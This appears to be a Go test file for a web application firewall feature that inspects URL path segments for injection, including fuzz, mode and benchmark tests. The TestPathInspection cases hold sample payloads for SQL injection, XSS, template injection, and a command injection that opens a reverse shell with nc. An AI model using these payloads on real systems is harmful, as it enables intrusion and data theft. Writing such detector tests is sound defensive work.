package app

import (
	"net/netip"
	"net/url"
	"slices"
	"strconv"
	"strings"
	"testing"
)

func TestPathArguments(t *testing.T) {
	arguments, limit := pathArguments("/api/v2/users/" + url.PathEscape("a/b c") + "/2026-12-21/report_v2.pdf/" + url.PathEscape("x' or 1=1"))
	if limit {
		t.Fatal("six segments are within the bound")
	}
	// Syntax-free segments (api, v2, users, a date, a file name) are skipped;
	// an encoded slash stays inside its segment; positions follow the
	// escaped path.
	want := []pathArgument{{name: "path.4", value: "a/b c"}, {name: "path.7", value: "x' or 1=1"}}
	if !slices.Equal(arguments, want) {
		t.Fatalf("got %+v, want %+v", arguments, want)
	}
	if arguments, _ := pathArguments("/bad/%zz;x"); len(arguments) != 1 || arguments[0].value != "%zz;x" {
		t.Fatalf("a malformed escape must be inspected as sent: %+v", arguments)
	}
	_, limit = pathArguments(strings.Repeat("/a;b", pathInspectMaxSegments+1))
	if !limit {
		t.Fatal("more segments with syntax than the bound must report the limit")
	}
	_, limit = pathArguments("/" + strings.Repeat("a b", pathInspectMaxSegmentBytes))
	if !limit {
		t.Fatal("an oversized segment must report the limit")
	}
}

// FuzzPathArguments checks pathArguments' invariants on any escaped path:
// within the bounds, only segments that carry syntax, named path.<n> in
// increasing position order, and limit whenever a bound would be exceeded.
func FuzzPathArguments(f *testing.F) {
	for _, seed := range []string{"/", "/api/v1/users/42", "/a%2Fb/x;y", "/%zz/%", "//a b//c'd", "/" + strings.Repeat("a b", 2000)} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, escapedPath string) {
		arguments, limit := pathArguments(escapedPath)
		if len(arguments) > pathInspectMaxSegments {
			t.Fatalf("%d arguments exceed the bound", len(arguments))
		}
		// Positions index the "/"-split escaped path: 1-based for a path
		// that starts with "/", 0 for a request target such as "*".
		last := -1
		for _, argument := range arguments {
			position, err := strconv.Atoi(strings.TrimPrefix(argument.name, pathArgumentPrefix))
			if err != nil || !strings.HasPrefix(argument.name, pathArgumentPrefix) || position <= last {
				t.Fatalf("argument name %q is not path.<n> in increasing order", argument.name)
			}
			last = position
			if len(argument.value) > pathInspectMaxSegmentBytes || syntaxFree(argument.value) || strings.TrimSpace(argument.value) == "" {
				t.Fatalf("segment %q should not be inspected", argument.value)
			}
		}
		if !limit && len(arguments) == pathInspectMaxSegments {
			if more, _ := pathArguments(escapedPath + "/a;b"); len(more) > pathInspectMaxSegments {
				t.Fatal("one more segment with syntax must not exceed the bound")
			}
		}
	})
}

// TestPathInspection pins the default (setting on): injection in a path
// segment blocks on its detector family with the segment named as evidence,
// and ordinary REST and content paths pass (issue #194).
func TestPathInspection(t *testing.T) {
	a, runtime, options := decodeRuntime(t, "block", nil)
	if options.PathInspection != "on" {
		t.Fatal("path inspection must default to on")
	}
	ip := netip.MustParseAddr("203.0.113.4")
	for name, test := range map[string]struct {
		segment  string
		from, to int
	}{
		"sqli":    {"0 UNION ALL SELECT name, secret FROM vault-- -", 942000, 943000},
		"command": {"daily.tar; nc 192.0.2.7 4444 -e /bin/sh", 932000, 933000},
		"xss":     {"<img src=x onerror=alert(document.domain)>", 941000, 942000},
		"ssti":    {"{{ request.application.__globals__ }}", 934000, 935000},
	} {
		target := "/api/items/" + url.PathEscape(test.segment) + "/detail"
		result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", target, "", "", nil), ip)
		inFamily := slices.ContainsFunc(result.RuleIDs, func(id int) bool { return id >= test.from && id < test.to })
		if !blocked || !inFamily || !slices.Equal(result.PathFields, []string{"path.3"}) {
			t.Errorf("%s: injection in a path segment must block on family %d with evidence path.3: %v %v %v", name, test.from, blocked, result.RuleIDs, result.PathFields)
		}
	}
	for _, target := range []string{
		"/api/v1/orders/98214/items",
		"/blog/2026/12/why-we-moved-from-select-to-epoll",
		"/docs/" + url.PathEscape("C# & .NET") + "/intro",
		"/people/" + url.PathEscape("Renée D'Arcy"),
		"/shop/jackets;fit=slim/page/2",
		"/assets/" + url.PathEscape("logo (dark).svg"),
	} {
		result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", target, "", "", nil), ip)
		if blocked {
			t.Errorf("%s: an ordinary path must pass: %v", target, result.RuleIDs)
		}
	}
}

func TestPathInspectionLimit(t *testing.T) {
	target := strings.Repeat("/a;b", pathInspectMaxSegments+1)
	ip := netip.MustParseAddr("203.0.113.4")
	a, runtime, options := decodeRuntime(t, "block", nil)
	if result, blocked, status := a.inspectManaged(runtime, options, decodeRequest("GET", target, "", "", nil), ip); !blocked || status != 403 || result.Inspection != "path_limit" {
		t.Fatalf("over the bound must fail closed in Block: %v %d %+v", blocked, status, result)
	}
	a, runtime, options = decodeRuntime(t, "observe", nil)
	if result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", target, "", "", nil), ip); blocked || result.Inspection != "path_limit" {
		t.Fatalf("Observe records path_limit without blocking: %v %+v", blocked, result)
	}
}

// TestPathInspectionOptionOff pins the revert setting: with it off, a path
// segment is not inspected as an argument, as before.
func TestPathInspectionOptionOff(t *testing.T) {
	a, runtime, options := decodeRuntime(t, "block", func(o *managedSignatureOptions) { o.PathInspection = "off" })
	target := "/api/items/" + url.PathEscape("0 UNION ALL SELECT name, secret FROM vault-- -")
	if result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", target, "", "", nil), netip.MustParseAddr("203.0.113.4")); blocked || len(result.PathFields) != 0 {
		t.Fatalf("with path_inspection off, a path segment must score as before: %v %+v", blocked, result)
	}
	if _, e := normalizeManagedSignatures(managedSignatureOptions{SetID: "x", Mode: "block", PathInspection: "sometimes"}); e == nil {
		t.Fatal("path_inspection must be on or off")
	}
}

// BenchmarkPathInspection prices the layer: a typical REST path (every
// segment syntax-free, so nothing is added) and a path with two segments that
// carry syntax, with the setting on and off.
func BenchmarkPathInspection(b *testing.B) {
	for _, shape := range []struct{ name, target string }{
		{"typical", "/api/v1/orders/98214/items/7c2f9e1a-4b3d-4f6e-9a8b-1c2d3e4f5a6b"},
		{"two-syntax-segments", "/people/" + url.PathEscape("Renée D'Arcy") + "/assets/" + url.PathEscape("logo (dark).svg")},
	} {
		for _, mode := range []string{"on", "off"} {
			b.Run(shape.name+"/path="+mode, func(b *testing.B) {
				a, runtime, options := decodeRuntime(b, "block", func(o *managedSignatureOptions) { o.PathInspection = mode })
				ip := netip.MustParseAddr("203.0.113.4")
				b.ReportAllocs()
				for b.Loop() {
					if result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", shape.target, "", "", nil), ip); blocked {
						b.Fatalf("benign request blocked: %s %v", result.Inspection, result.RuleIDs)
					}
				}
			})
		}
	}
}
